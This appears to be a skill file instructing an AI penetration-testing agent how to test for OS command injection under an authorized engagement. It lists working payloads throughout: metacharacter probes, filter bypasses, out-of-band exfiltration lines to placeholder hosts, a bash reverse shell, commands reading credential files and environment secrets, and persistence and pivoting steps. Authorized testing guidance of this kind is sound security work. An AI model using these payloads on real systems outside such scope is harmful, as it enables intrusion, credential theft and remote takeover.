---
name: command-injection
description: "Invoke skill when the engagement authorizes OS command injection testing: shell metacharacter probing, blind and OOB confirmation, argument injection, filter bypass, and escalation to a stable shell or reverse connection."
---

# OS Command Injection

Companion to `api-security`. Standing finding quality gates apply — a `;` that changes the page is not proof; a command whose output you can read is.

## Boundaries

- Time-based and OOB confirmation before any destructive command. `id`, `whoami`, `hostname`, `uname -a` are the only first commands.
- A reverse shell is in bounds only when the engagement covers it and the worker can receive (check egress and the listener port first).
- Do not chain `rm`, `mv`, or service restarts on the first pass.

## Phase 1: find the sink

Anything that shells out:

- `host=`, `ip=`, `domain=`, `target=`, `url=` in ping/traceroute/nslookup/dig features
- `file=`, `path=`, `dir=`, `name=` in convert/compress/backup/export features
- `cmd=`, `exec=`, `run=`, `query=` in admin consoles
- Image/PDF/video processing (ImageMagick, ffmpeg, Ghostscript), archive extraction, git/svn operations
- Filename fields passed to a shell, `Content-Disposition` builders, cron/backup schedulers
- SSRF-adjacent: any "fetch this URL" that shells to `curl`/`wget`

## Phase 2: probe the metacharacters

Send each separator with a benign command and compare against baseline:

```
; id        | id        || id        & id        && id
`id`        $(id)       %0aid      %0did      %0a id %0a
```

- **In-band**: output appears in the response. Done — record it.
- **Blind**: no output. Move to time-based: `; sleep 5`, `| ping -c 5 127.0.0.1`, `$(sleep 5)`.
- **OOB**: `; curl http://LISTENER/$(whoami)`, `; nslookup $(id).LISTENER`, `; ping -c1 $(hostname).LISTENER`.

Windows equivalents: `& whoami`, `| whoami`, `&& whoami`, `%0a whoami`, `& ping -n 5 127.0.0.1`.

## Phase 3: bypass the filter

- Space blocked: `${IFS}`, `$IFS$9`, `<`, `%09`, `{cat,/etc/passwd}`
- Slash blocked: `${PATH:0:1}`, `cd /;cat etc/passwd`
- Keyword blocked: `c\at`, `'c'a't`, `$@`, `who$@ami`
- Quotes blocked: `$IFS`, backslash escapes
- Newline blocked: `%0a` may still work where `;` does not
- Encoding: URL, double-URL, base64 pipe `|base64 -d|sh`
- Argument injection instead of shell injection: `--output=/tmp/x`, `-o`, `--config`, `--upload-file` when the value is concatenated without a shell

## Phase 4: confirm and stabilise

```bash
# in-band confirmation
curl -s "https://host/ping?host=127.0.0.1;id"

# blind, time-based
time curl -s "https://host/ping?host=127.0.0.1;sleep%205"

# OOB with a listener
python3 -m http.server 8000 &
curl -s "https://host/ping?host=127.0.0.1;curl%20http://ATTACKER:8000/$(whoami)"
```

Then a stable channel: `; bash -c 'bash -i >& /dev/tcp/ATTACKER/4444 0>&1'`, or a sliver implant if the host can reach the C2.

## Phase 5: escalate the impact

- Identity and privilege: `id`, `sudo -n -l`, `cat /etc/passwd`
- Container check: `cat /proc/1/cgroup`, `ls /.dockerenv`, `mount | grep -E 'docker|overlay'`
- Credentials in env: `env`, `cat ~/.aws/credentials`, `cat /proc/self/environ`
- Pivot: internal reachability from the host (`ip a`, `ss -tlnp`), then chisel/ligolo if the engagement covers pivoting
- Persistence only when asked: cron, systemd unit, authorized_keys

## Completion self-check

- [ ] The separator that worked is named, with the exact payload
- [ ] Command output captured verbatim (in-band) or timing/callback recorded (blind/OOB)
- [ ] The executing user is identified
- [ ] The filter that was bypassed is named
- [ ] Impact stated: what the shell can reach, and what it cannot

## Worker checklist

- [ ] Baseline response and timing saved before the first probe
- [ ] `id`/`whoami` only on the first successful injection
- [ ] Time-based uses `sleep 5` and a measured `time` — not a guess
- [ ] OOB listener started before the payload, URL recorded in evidence
- [ ] Reverse shell only after in-band or OOB is already proven
- [ ] `report_finding` only after output or callback; a lone `;` is an inferred fact

## Penetration testing checklist

- [ ] Every shell-out input enumerated, including file and filename fields
- [ ] All separator classes tried: `;`, `|`, `||`, `&`, `&&`, backtick, `$()`, newline
- [ ] Blind path covered with time-based and OOB before calling a sink clean
- [ ] Filter bypass attempted with at least three distinct techniques
- [ ] Argument injection tried where shell injection is blocked
- [ ] Executing user and privilege level identified
- [ ] Container/VM context determined
- [ ] Evidence carries the payload, the output, and the blocked defenses
